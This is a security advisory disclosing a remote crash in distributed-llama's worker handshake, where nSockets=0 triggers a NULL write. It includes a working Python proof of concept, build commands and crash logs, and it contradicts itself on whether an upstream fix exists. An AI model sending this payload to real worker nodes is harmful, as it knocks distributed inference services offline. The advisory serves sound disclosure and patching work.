# distributed-llama — unauthenticated worker handshake with `nSockets=0` writes to a NULL `std::vector` slot (CWE-476/787)

**Date:** 2026-12-16
**Target:** b4rtaz/distributed-llama, `src/nn/nn-network.cpp` (`NnNetwork::serve`), current `main` at commit `2c00f656d988` (2026-12-10)
**Reporter:** Xinyu.Su — Information Engineering University, Zhengzhou, China (xinyu.su@zut.edu.cn)
**Status:** Reported upstream as issue #308 (2026-12-16). Maintainer confirmed and fixed in commit `88e1cf3435a97c66472089afb5a2ba88f8144ea9` (2026-12-16): `if (nSockets == 0 || nodeIndex >= nSockets) throw NnTransferSocketException(...)`. Issue closed as completed. Vulnerable versions: all commits before `88e1cf3435a9` (reproduced on `2c00f656d988`). Submitted to VulDB on 2026-12-17 (CVE request pending); not submitted to MITRE to avoid duplicate IDs. No matching CVE/GHSA found.

---

## 1. Summary

The worker process accepts an unauthenticated TCP connection on `0.0.0.0:9990`
by default. The first field of the handshake is `nSockets`, a 32-bit unsigned
integer read directly from the socket:

```cpp
// src/nn/nn-network.cpp:422  NnNetwork::serve()
readSocket(rootSocketFd, &nSockets, sizeof(nSockets));   // attacker-controlled
NnUint nNodes = nSockets - 1;
readSocket(rootSocketFd, &nodeIndex, sizeof(nodeIndex));

std::vector<NnSocket> sockets(nSockets);   // size 0 when nSockets == 0
sockets[0].assign(rootSocket.release());   // out-of-range access
```

There is no lower bound on `nSockets`. When an attacker sends `nSockets = 0`:

* `nNodes = 0 - 1 = 0xffffffff` (UINT32_MAX);
* `std::vector<NnSocket> sockets(0)` has no elements, so `sockets[0]` refers to
  the vector's null data pointer;
* `NnSocket::assign()` (`nn-network.cpp:313-317`) first dereferences that
  pointer in `assert(this->fd == -1)` (Debug/ASan: NULL read) and then executes
  `this->fd = fd` (Release/`NDEBUG`: NULL write).

A single TCP connection carrying eight bytes is enough to crash the worker
with SIGSEGV in both Release and Debug/ASan builds. The same malformed value
also propagates into a `0xffffffff`-iteration loop over the other handshake
fields if the first access is bypassed.

## 2. Affected component

| Item | Value |
|---|---|
| Product | b4rtaz/distributed-llama |
| Component | `src/nn/nn-network.cpp`, `NnNetwork::serve()` (`:422`, `:431-438`), `NnSocket::assign()` (`:313`) |
| Entry point | `runWorkerApp()` → `NnNetwork::serve(args->host, args->port)`, `src/app.cpp:342` |
| Default listener | `0.0.0.0:9990` (`src/app.cpp:53-54`) |
| Version | current `main` (commit `2c00f656d988`, 2026-12-10); no upstream fix |
| Authentication | none in the handshake |
| Impact | remote denial of service (worker process termination) |
| CWE | CWE-476 (NULL Pointer Dereference); CWE-787 (Out-of-bounds Write) as the Release-build consequence |
| CVSS v3.1 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H = 7.5` (High) |

## 3. Root cause

`nSockets` is a wire-format field that the worker treats as trusted. It is used
as the size of `std::vector<NnSocket> sockets` and then immediately as if at
least one element existed (`sockets[0]`), with no check that `nSockets >= 2`
(one root socket plus at least one worker) and no check that `nodeIndex < nNodes`.

This is a distinct defect from the worker-protocol string-length issue fixed by
upstream PR #295 (`readString` / weight `opName` length and NUL checks). PR #295
is already present in the tested tree (`MAX_WIRE_STRING` at `nn-network.cpp:28`)
and does not validate `nSockets`, `nodeIndex`, or the `sockets[0]` index.

## 4. Proof of concept

`pocs/poc_worker_nsockets0.py` starts the worker, connects to its listener and
sends the two handshake fields as little-endian `uint32_t`:

```python
s = socket.create_connection(("127.0.0.1", 9990), timeout=3)
s.sendall(struct.pack("<II", 0, 0))   # nSockets = 0, nodeIndex = 0
s.close()
```

Build and run (Linux):

```sh
make -j4 dllama                       # Release (NDEBUG)
./dllama worker --port 9990 &
python3 pocs/poc_worker_nsockets0.py  # worker exits with SIGSEGV (-11)

make clean && make DEBUG=1 -j4 dllama # ASan build
python3 pocs/poc_worker_nsockets0.py  # ASan: SEGV on address 0x0, exit -6
```

Verified results:

* Release `-O3`: worker exit status `-11` (SIGSEGV); gdb backtrace in
  `evidence/gdb-nsockets0.txt` shows `NnNetwork::serve()` with `rdx=0`, `rcx=0`
  and `r12=0xffffffff` (`nNodes`).
* Debug `-g -fsanitize=address`: exit status `-6`;
  `evidence/asan-nsockets0.txt`:
  `AddressSanitizer: SEGV on unknown address 0x000000000000`,
  `NnSocket::assign(int) src/nn/nn-network.cpp:314`,
  `NnNetwork::serve(char const*, int) src/nn/nn-network.cpp:438`.

## 5. Impact

An unauthenticated remote attacker who can reach the worker port can terminate
the worker immediately and repeatedly. In a distributed deployment, the root
node cannot make progress until the worker is restarted, so all inference
requests sharing that worker are interrupted. No model file, credentials, or
user interaction is required. The write target is a fixed invalid address
(NULL), so this is a deterministic denial of service rather than a reliable
code-execution primitive.

## 6. Fix

Validate the handshake before constructing or indexing any socket array:

```cpp
readSocket(rootSocketFd, &nSockets, sizeof(nSockets));
readSocket(rootSocketFd, &nodeIndex, sizeof(nodeIndex));
if (nSockets < 2 || nodeIndex >= nSockets - 1)
    throw NnConnectionSocketException("invalid worker handshake");

std::vector<NnSocket> sockets(nSockets);
sockets[0].assign(rootSocket.release());
```

Also bound the per-peer `hostLen` before `new char[hostLen]` and require it to
be NUL-terminated (the same class of issue PR #295 addressed for `readString`).

## 7. Dedup / disclosure notes

* GitHub issue search in `b4rtaz/distributed-llama` for `nSockets`, `crash`,
  `security`, `vulnerability` found no report of this handshake fault; PR #295
  is about wire strings only.
* No CVE/GHSA record matching an `nSockets=0` worker handshake was found on
  2026-12-16.
* Suggested disclosure: upstream GitHub issue + MITRE CNA of Last Resort CVE
  request; the PoC above and the two evidence logs are the public references.
